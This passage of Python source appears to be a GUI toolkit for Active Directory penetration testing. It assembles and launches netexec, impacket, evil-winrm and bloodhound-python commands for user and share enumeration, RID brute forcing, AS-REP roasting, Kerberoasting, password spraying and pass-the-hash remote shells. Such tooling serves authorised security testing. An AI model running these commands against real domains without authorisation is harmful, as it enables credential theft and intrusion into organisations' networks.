                       "need sudo or run a server launch in an external terminal.").pack(anchor="w", padx=8, pady=4)
        b1 = ttk.Frame(info); b1.pack(fill="x", padx=8, pady=4)
        ttk.Button(b1, text="Check status", command=self._bh_check).pack(side="left", padx=4)
        ttk.Button(b1, text="Check & install ingestor", command=self._bh_check_install).pack(side="left", padx=4)
        ttk.Button(b1, text="Install BloodHound CE (Docker)", command=self._bh_install_docker).pack(side="left", padx=4)
        ttk.Button(b1, text="Install via apt (+neo4j)", command=self._bh_install_apt).pack(side="left", padx=4)

        run = ttk.LabelFrame(tab, text="Run ingestor (bloodhound-python)"); run.pack(fill="x", padx=8, pady=6)
        rr = ttk.Frame(run); rr.pack(fill="x", padx=8, pady=4)
        ttk.Label(rr, text="Collection method:").pack(side="left")
        ttk.Combobox(rr, textvariable=self.bh_collect, width=16, state="readonly",
                     values=["All", "Default", "DCOnly", "Group", "LocalAdmin",
                             "Session", "LoggedOn", "Trusts", "ACL", "Container"]).pack(side="left", padx=6)
        ttk.Button(rr, text="Run collection", command=self._bh_run_ingestor).pack(side="left", padx=10)
        ttk.Label(run, wraplength=1050, foreground="#666",
                  text="Uses the shared user/pass (or NT hash), domain, and DC IP. "
                       "Output .zip lands in the Output dir.").pack(anchor="w", padx=8, pady=2)

    # ================================================================ #
    # shared helpers
    # ================================================================ #
    def _dc(self):
        return self.dc_ip.get().strip() or self.target_ip.get().strip()

    def _host(self):
        return self.target_ip.get().strip() or self.dc_ip.get().strip()

    def _exploit_host(self):
        h = self.exploit_host.get().strip()
        if h:
            return h
        t = self.target_ip.get().strip()
        if t and "/" not in t and "-" not in t and not os.path.exists(t):
            return t
        return self.dc_ip.get().strip() or "<HOST>"

    def _domain_args(self):
        d = self.domain.get().strip()
        return ["-d", d] if d else []

    def _nxc_auth(self):
        u, p, h = self.single_user.get().strip(), self.single_pass.get().strip(), self.nt_hash.get().strip()
        if u and h:
            return ["-u", u, "-H", h]
        if u:
            return ["-u", u, "-p", p]
        if self.userlist.get().strip():
            return ["-u", self.userlist.get().strip(), "-p", self.passlist.get().strip() or ""]
        return None

    def _base(self, proto, target):
        return [self.nxc_bin.get().strip(), proto, target]

    def _imp_domcreds(self):
        s = ""
        if self.domain.get().strip():
            s += self.domain.get().strip() + "/"
        s += self.single_user.get().strip()
        pwd = self.single_pass.get().strip()
        if pwd and not self.nt_hash.get().strip():
            s += ":" + pwd
        return s

    def _imp_conn(self):
        return f"{self._imp_domcreds()}@{self._exploit_host()}"

    def _impacket_bin(self, tool):
        for c in (f"impacket-{tool}", f"impacket-{tool.lower()}", f"{tool}.py", tool):
            if shutil.which(c):
                return c
        return f"impacket-{tool.lower()}"

    # ---- evil-winrm ---- #
    def _build_evilwinrm_cmd(self):
        host = self.ew_host.get().strip() or self._exploit_host()
        user = self.ew_user.get().strip() or self.single_user.get().strip()
        parts = ["evil-winrm", "-i", host, "-u", user]
        h = self.ew_hash.get().strip() or self.nt_hash.get().strip()
        pw = self.ew_pass.get().strip() or self.single_pass.get().strip()
        if h:
            parts += ["-H", h]
        elif pw:
            parts += ["-p", pw]
        if self.ew_ssl.get():
            parts += ["-S"]
        if self.ew_scripts.get().strip():
            parts += ["-s", self.ew_scripts.get().strip()]
        if self.ew_exes.get().strip():
            parts += ["-e", self.ew_exes.get().strip()]
        cmd = " ".join(shlex.quote(p) for p in parts)
        if self.ew_extra.get().strip():
            cmd += " " + self.ew_extra.get().strip()
        self.ew_cmd.delete("1.0", "end")
        self.ew_cmd.insert("1.0", cmd)

    def _run_evilwinrm(self):
        if not self.ew_cmd.get("1.0", "end").strip():
            self._build_evilwinrm_cmd()
        cmd = self.ew_cmd.get("1.0", "end").strip()
        if cmd:
            self._launch_terminal(cmd, title="evil-winrm")

    # ================================================================ #
    # recon jobs
    # ================================================================ #
    def _smb_flag_job(self, label, flag, anon=False):
        cmd = self._base("smb", self._dc())
        cmd += (["-u", "", "-p", ""] if anon else (self._nxc_auth() or ["-u", "", "-p", ""]))
        cmd += self._domain_args() + [flag]
        return {"label": label, "argv": cmd}

    def _list_modules_job(self, proto):
        return {"label": f"List {proto.upper()} modules", "argv": self._base(proto, self._dc()) + ["-L"]}

    def _module_set_jobs(self, proto, modules_csv):
        jobs, auth = [], (self._nxc_auth() or ["-u", "", "-p", ""])
        for m in [x.strip() for x in modules_csv.split(",") if x.strip()]:
            jobs.append({"label": f"{proto.upper()} module: {m}",
                         "argv": self._base(proto, self._dc()) + auth + self._domain_args() + ["-M", m]})
        return jobs

    def _build_recon_jobs(self):
        jobs, c = [], self.chk
        if c["smb_null"].get():
            jobs.append({"label": "SMB null info", "argv": self._base("smb", self._dc()) + ["-u", "", "-p", ""]})
        if c["smb_guest"].get():
            jobs.append({"label": "SMB guest", "argv": self._base("smb", self._dc()) + ["-u", "guest", "-p", ""]})
        if c["smb_users"].get():
            jobs.append(self._smb_flag_job("SMB users", "--users"))
        if c["smb_groups"].get():
            jobs.append(self._smb_flag_job("SMB groups", "--groups"))
        if c["smb_shares"].get():
            jobs.append(self._smb_flag_job("SMB shares", "--shares"))
        if c["smb_rid"].get():
            jobs.append({"label": "RID brute (null)", "argv": self._base("smb", self._dc()) + ["-u", "", "-p", "", "--rid-brute"]})
            jobs.append({"label": "RID brute (guest)", "argv": self._base("smb", self._dc()) + ["-u", "guest", "-p", "", "--rid-brute"]})
        if c["smb_passpol"].get():
            jobs.append(self._smb_flag_job("Password policy", "--pass-pol"))
        if c["smb_loggedon"].get():
            jobs.append(self._smb_flag_job("Logged-on users", "--loggedon-users"))
        if c["smb_sessions"].get():
            jobs.append(self._smb_flag_job("Sessions", "--sessions"))

        def ldap_job(label, *flags):
            auth = self._nxc_auth() or ["-u", "", "-p", ""]
            return {"label": label, "argv": self._base("ldap", self._dc()) + auth + self._domain_args() + list(flags)}

        if c["ldap_users"].get():
            jobs.append(ldap_job("LDAP users", "--users"))
        if c["ldap_groups"].get():
            jobs.append(ldap_job("LDAP groups", "--groups"))
        if c["ldap_asrep"].get():
            jobs.append(ldap_job("AS-REP roast", "--asreproast", self._loot_path("asreproast.txt")))
        if c["ldap_kerb"].get():
            jobs.append(ldap_job("Kerberoast", "--kerberoast", self._loot_path("kerberoast.txt")))
        if c["ldap_nopreauth"].get():
            jobs.append(ldap_job("Pwd not required", "--password-not-required"))
        if c["ldap_deleg"].get():
            jobs.append(ldap_job("Trusted for delegation", "--trusted-for-delegation"))
        if c["ldap_admincount"].get():
            jobs.append(ldap_job("adminCount=1", "--admin-count"))

        if c["ftp_anon"].get():
            jobs.append({"label": "FTP anonymous", "argv": self._base("ftp", self._host()) + ["-u", "anonymous", "-p", ""]})
        if c["ftp_guest"].get():
            jobs.append({"label": "FTP guest", "argv": self._base("ftp", self._host()) + ["-u", "guest", "-p", ""]})
        if c["ftp_creds"].get():
            auth = self._nxc_auth()
            if auth:
                jobs.append({"label": "FTP creds", "argv": self._base("ftp", self._host()) + auth})

        if c["spray"].get():
            ul, pl = self.userlist.get().strip(), self.passlist.get().strip()
            if ul and pl:
                cmd = self._base("smb", self._dc()) + ["-u", ul, "-p", pl, "--continue-on-success"]
                if self.paired_spray.get():
                    cmd.append("--no-bruteforce")
                jobs.append({"label": "Password spray", "argv": cmd + self._domain_args()})
            else:
                self._q.put(("line", "[!] Spray skipped: need user list AND password list.\n"))

        if c["mod_smb_set"].get():
            jobs += self._module_set_jobs("smb", self.smb_modules.get())
        if c["mod_ldap_set"].get():
            jobs += self._module_set_jobs("ldap", self.ldap_modules.get())

        extra = []
        if self.nxc_extra.get().strip():
            try:
                extra = shlex.split(self.nxc_extra.get().strip())
            except ValueError:
                extra = self.nxc_extra.get().strip().split()
        nxc_names = {"nxc", "netexec", "crackmapexec"}
        if extra:
            for j in jobs:
                if j["argv"] and os.path.basename(j["argv"][0]) in nxc_names:
                    j["argv"] = j["argv"] + extra
        return jobs

    def _run_recon(self):
        if not self._dc():
            messagebox.showwarning("Missing target", "Set a Target and/or DC first.")
            return
        jobs = self._build_recon_jobs()
        if not jobs:
            messagebox.showinfo("Nothing selected", "Tick at least one recon task.")
            return
        self._run_jobs(jobs)

    def _run_adhoc_module(self):
        m = self.module_name.get().strip()
        if not m:
            messagebox.showinfo("No module", "Enter a module name.")
            return
        auth = self._nxc_auth() or ["-u", "", "-p", ""]
        argv = self._base(self.module_proto.get(), self._dc()) + auth + self._domain_args() + ["-M", m]
        self._run_jobs([{"label": f"module {m}", "argv": argv}])

    # ================================================================ #
    # bloodhound
    # ================================================================ #
    def _console_line(self, text):
        self.console.insert("end", text)
        self.console.see("end")

    def _bh_check(self):
        self._console_line("\n[*] BloodHound dependency check\n")
        checks = {
            "bloodhound-python (ingestor)": shutil.which("bloodhound-python") or shutil.which("bloodhound.py"),
            "pipx": shutil.which("pipx"),
            "pip3": shutil.which("pip3") or shutil.which("pip"),
            "neo4j": shutil.which("neo4j"),
            "docker": shutil.which("docker"),
            "bloodhound (apt app)": shutil.which("bloodhound"),
        }
        for name, path in checks.items():
            self._console_line(f"    [{'+' if path else '-'}] {name}: {path or 'not found'}\n")

    def _bh_check_install(self):
        if shutil.which("bloodhound-python") or shutil.which("bloodhound.py"):
            self._console_line("\n[+] bloodhound-python already installed. Nothing to do.\n")
            return
        self._console_line("\n[*] Ingestor missing - installing...\n")
        if shutil.which("pipx"):
            argv = ["pipx", "install", "bloodhound"]
        elif shutil.which("pip3"):
            argv = ["pip3", "install", "--break-system-packages", "bloodhound"]
        else:
            argv = ["pip", "install", "--break-system-packages", "bloodhound"]
        self._run_jobs([{"label": "Install bloodhound-python", "argv": argv}])

    def _bh_install_docker(self):
        # BloodHound CE quickstart; runs a server, needs sudo for docker -> terminal
        cmd = ("mkdir -p ~/bloodhound-ce && cd ~/bloodhound-ce && "
               "curl -L https://ghst.ly/getbhce -o docker-compose.yml && "
               "sudo docker compose up")
        self._launch_terminal(cmd, title="bloodhound_ce")

    def _bh_install_apt(self):
        cmd = "sudo apt update && sudo apt install -y bloodhound neo4j"
        self._launch_terminal(cmd, title="bloodhound_apt")

    def _bh_run_ingestor(self):
        if not self.single_user.get().strip():
            messagebox.showwarning("Missing creds", "Set a single user (and pass or NT hash) in the shared config.")
            return
        binname = "bloodhound-python" if shutil.which("bloodhound-python") else "bloodhound-python"
        argv = [binname, "-u", self.single_user.get().strip()]
        h = self.nt_hash.get().strip()
        if h:
            argv += ["--hashes", h if ":" in h else ":" + h]
        elif self.single_pass.get().strip():
            argv += ["-p", self.single_pass.get().strip()]
        if self.domain.get().strip():
            argv += ["-d", self.domain.get().strip()]
        if self._dc():
            argv += ["-ns", self._dc()]
        argv += ["-c", self.bh_collect.get(), "--zip"]
        os.makedirs(self.outdir.get(), exist_ok=True)
        self._run_jobs([{"label": "bloodhound-python collection", "argv": argv, "cwd": self.outdir.get()}])

    # ================================================================ #
    # job runner / terminal / plumbing
    # ================================================================ #
    def _run_jobs(self, jobs):
        if self._running:
            messagebox.showinfo("Busy", "A batch is already running.")
            return
        self._open_logfile()
        self._stop.clear()
        self._set_running(True)
        threading.Thread(target=self._worker, args=(jobs,), daemon=True).start()

    def _worker(self, jobs):
        for job in jobs:
            if self._stop.is_set():
                self._emit("\n[!] Stopped by user.\n"); break
            pretty = " ".join(shlex.quote(a) for a in job["argv"])
            self._emit(f"\n{'='*74}\n[*] {job['label']}\n[>] {pretty}\n{'='*74}\n")
            try:
                proc = subprocess.Popen(job["argv"], stdout=subprocess.PIPE,
                                        stderr=subprocess.STDOUT, text=True, bufsize=1,
                                        cwd=job.get("cwd"))
                self._current = proc
                for line in proc.stdout:
                    self._emit(strip_ansi(line))
                proc.wait()
            except FileNotFoundError:
                self._emit(f"[!] Not found: {job['argv'][0]} (install it or fix the path)\n")
            except Exception as e:  # noqa: BLE001
                self._emit(f"[!] Error: {e}\n")
            finally:
                self._current = None
        self._q.put(("done", None))

    def _stop_jobs(self):
        self._stop.set()
        if self._current and self._current.poll() is None:
            try:
                self._current.terminate()
            except Exception:  # noqa: BLE001
                pass

    def _launch_terminal(self, command_str, title="adpt"):
        try:
            runners = os.path.join(self.outdir.get(), ".runners")
            os.makedirs(runners, exist_ok=True)
            ts = datetime.now().strftime("%H%M%S")
            system = platform.system()
            body = "#!/bin/bash\n" + command_str + "\necho; echo '[session ended]'; exec bash\n"

            if system == "Darwin":
                path = os.path.join(runners, f"{title}_{ts}.command")
                with open(path, "w") as fh:
                    fh.write(body)
                os.chmod(path, 0o700)
                subprocess.Popen(["open", path])
                self._emit(f"[i] Launched in Terminal.app: {command_str}\n")
                return

            path = os.path.join(runners, f"{title}_{ts}.sh")
            with open(path, "w") as fh:
                fh.write(body)
            os.chmod(path, 0o700)

            override = self.term_cmd.get().strip()
            if override:
                cmd = override.replace("{script}", path) if "{script}" in override else f"{override} {path}"
                subprocess.Popen(shlex.split(cmd))
                self._emit(f"[i] Launched: {command_str}\n")
                return

            for term, args in (("x-terminal-emulator", ["-e", "bash", path]),
                               ("gnome-terminal", ["--", "bash", path]),
                               ("konsole", ["-e", "bash", path]),
                               ("xfce4-terminal", ["-x", "bash", path]),
                               ("xterm", ["-e", "bash", path])):
                if shutil.which(term):
                    subprocess.Popen([term] + args)
                    self._emit(f"[i] Launched in {term}: {command_str}\n")
                    return
            self._emit("[!] No terminal emulator found. Set 'Terminal cmd' in config "
                       "with a {script} placeholder, e.g. 'gnome-terminal -- bash {script}'.\n")
        except Exception as e:  # noqa: BLE001
            self._q.put(("line", f"[!] Terminal launch failed: {e}\n"))

    def _emit(self, text):
        self._q.put(("line", text))
        if self._logfile:
            try:
                self._logfile.write(text); self._logfile.flush()
            except Exception:  # noqa: BLE001
                pass

    def _poll(self):
        try:
            while True:
                kind, payload = self._q.get_nowait()
                if kind == "line":
                    self.console.insert("end", payload)
                    self.console.see("end")
                elif kind == "done":
                    self._set_running(False)
                    self._close_logfile()
        except queue.Empty:
            pass
        self.root.after(100, self._poll)

    def _set_running(self, running):
        self._running = running
        self.run_btn.config(state="disabled" if running else "normal")
        self.stop_btn.config(state="normal" if running else "disabled")

    def _loot_path(self, name):
        os.makedirs(self.outdir.get(), exist_ok=True)
        return os.path.join(self.outdir.get(), name)

    def _open_logfile(self):
        try:
            os.makedirs(self.outdir.get(), exist_ok=True)
            ts = datetime.now().strftime("%Y%m%d_%H%M%S")
            path = os.path.join(self.outdir.get(), f"adpt_{ts}.log")
            self._logfile = open(path, "a", encoding="utf-8")
            self._emit(f"[i] Logging to {path}\n")
        except Exception as e:  # noqa: BLE001
            self._logfile = None
            self._q.put(("line", f"[!] Could not open log: {e}\n"))

    def _close_logfile(self):
        if self._logfile:
            try:
                self._logfile.close()
            finally:
                self._logfile = None

    def _init_sash(self):
        try:
            h = self.main_paned.winfo_height()
            if h > 200:
                self.main_paned.sashpos(0, int(h * 0.58))
        except Exception:  # noqa: BLE001
            pass

    def _build_console(self):
        f = ttk.LabelFrame(self.main_paned, text="Output (drag the divider above to resize)")
        self.console = scrolledtext.ScrolledText(f, wrap="word", height=16,
                                                 bg="#101418", fg="#d6e2ea",
                                                 insertbackground="#d6e2ea",
                                                 font=("Menlo", 10))
        self.console.pack(fill="both", expand=True, padx=4, pady=4)
        cbar = ttk.Frame(f); cbar.pack(fill="x")
        ttk.Button(cbar, text="Clear console",
                   command=lambda: self.console.delete("1.0", "end")).pack(side="right", padx=4, pady=2)
        self.main_paned.add(f, weight=2)


def main():
    root = tk.Tk()
    ADPentestToolkit(root)
    root.mainloop()


if __name__ == "__main__":
    main()
